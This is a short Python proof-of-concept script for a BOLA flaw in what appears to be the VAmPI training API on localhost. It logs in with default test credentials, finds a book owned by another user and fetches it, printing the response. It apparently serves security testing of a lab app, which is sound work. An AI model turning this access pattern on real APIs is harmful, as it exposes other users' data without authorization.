"""Manual proof of concept for F-01: BOLA on GET /books/v1/{book_title}.

Logs in as name1, then tries to read a book that belongs to another user.

Usage:
    python poc/bola_manual.py
    VAMPI_URL=http://localhost:5000 python poc/bola_manual.py
"""

import os

import requests

BASE_URL = os.environ.get("VAMPI_URL", "http://localhost:5000").rstrip("/")
TIMEOUT = 10


def main() -> None:
    # 1. Log in as name1 and get a fresh token
    login = requests.post(
        f"{BASE_URL}/users/v1/login",
        json={"username": "name1", "password": "pass1"},
        timeout=TIMEOUT,
    )
    headers = {"Authorization": f"Bearer {login.json()['auth_token']}"}

    # 2. Get the list of all books
    books = requests.get(f"{BASE_URL}/books/v1", headers=headers, timeout=TIMEOUT).json()
    print("Book list:", books)

    # 3. Find a book that does NOT belong to name1
    other_book = next((book for book in books["Books"] if book["user"] != "name1"), None)
    if other_book is None:
        print("No book owned by another user was found.")
        return
    print("Another user's book:", other_book)

    # 4. Try to read that book as name1 (this is the BOLA test)
    response = requests.get(
        f"{BASE_URL}/books/v1/{other_book['book_title']}", headers=headers, timeout=TIMEOUT
    )
    print("Status code:", response.status_code)
    print("Response:", response.text)


if __name__ == "__main__":
    main()
